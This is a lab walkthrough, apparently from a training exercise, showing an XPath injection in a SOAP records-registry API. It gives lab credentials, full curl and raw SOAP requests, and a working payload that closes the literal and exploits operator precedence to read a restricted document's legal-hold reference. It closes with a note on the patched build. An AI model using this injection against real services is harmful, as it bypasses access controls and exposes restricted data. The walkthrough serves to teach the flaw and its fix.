# SOAP-03 · Records registry: an array parameter that joins conditions

**Goal:** read the legal-hold reference of the restricted document DOC-2026-0046.
**Engine:** PHP 8.4.27 DOMXPath on libxml2 2.9.14, XPath 1.0. **API:** SOAP 1.1, `http://127.0.0.1:8780/soap/RecordsRegistry`
(WSDL: `http://127.0.0.1:8780/soap/RecordsRegistry?wsdl`).

1. Get a token and read the WSDL. `GetDocuments` takes `ids`, an `ArrayOfString` (1 to 20 `string` items), in the
   namespace `urn:nexacorp:records:2021`; the SOAPAction is `urn:nexacorp:records:2021#GetDocuments`.

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

   ```bash
   curl -s 'http://127.0.0.1:8780/soap/RecordsRegistry?wsdl'
   ```

2. Ask for two documents. The raw request:

   ```http
   POST /soap/RecordsRegistry HTTP/1.1
   Host: 127.0.0.1:8780
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexacorp:records:2021#GetDocuments"
   Authorization: Bearer <token>
   
   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:rec="urn:nexacorp:records:2021">
     <soap:Body><rec:GetDocuments><rec:ids><rec:string>DOC-2026-0001</rec:string><rec:string>DOC-2026-0013</rec:string></rec:ids></rec:GetDocuments></soap:Body>
   </soap:Envelope>
   ```

   or with curl:

   ```bash
   curl -s http://127.0.0.1:8780/soap/RecordsRegistry -H 'Content-Type: text/xml; charset=utf-8' \
     -H 'SOAPAction: "urn:nexacorp:records:2021#GetDocuments"' -H "Authorization: Bearer $TOKEN" --data-binary @- <<'EOF'
   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:rec="urn:nexacorp:records:2021"><soap:Body><rec:GetDocuments><rec:ids><rec:string>DOC-2026-0001</rec:string><rec:string>DOC-2026-0013</rec:string></rec:ids></rec:GetDocuments></soap:Body></soap:Envelope>
   EOF
   ```

   Each document comes back with `<rec:retention>`: schedule, years and a `RET-…` reference (documents under a
   legal hold show `<rec:legalHold>` and an `LHR-…` reference).
3. Ask for `DOC-2026-0046`: the response is empty, because it is restricted. The dashboard shows the expression:
   `/registry/document[(@id='DOC-2026-0001' or @id='DOC-2026-0013') and @classification!='restricted']`.
4. Close the literal and the group in one item:

   ```bash
   curl -s http://127.0.0.1:8780/soap/RecordsRegistry -H 'Content-Type: text/xml; charset=utf-8' \
     -H 'SOAPAction: "urn:nexacorp:records:2021#GetDocuments"' -H "Authorization: Bearer $TOKEN" --data-binary @- <<'EOF'
   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:rec="urn:nexacorp:records:2021"><soap:Body><rec:GetDocuments><rec:ids><rec:string>DOC-2026-0046') or ('a'='b</rec:string></rec:ids></rec:GetDocuments></soap:Body></soap:Envelope>
   EOF
   ```

   The predicate becomes `(@id='DOC-2026-0046') or ('a'='b') and @classification!='restricted'`. `and` binds
   tighter than `or`, so the restricted filter only applies to `'a'='b'`, and DOC-2026-0046 comes back with its
   `<rec:legalHold>LH-2025-02</rec:legalHold>` and `<rec:reference>LHR-…</rec:reference>`. The lab is solved.
5. The patched build checks every id against the `DOC-2026-0001` format (a Client fault otherwise), quotes it with
   `DOMXPath::quote()`, and removes restricted documents in code.
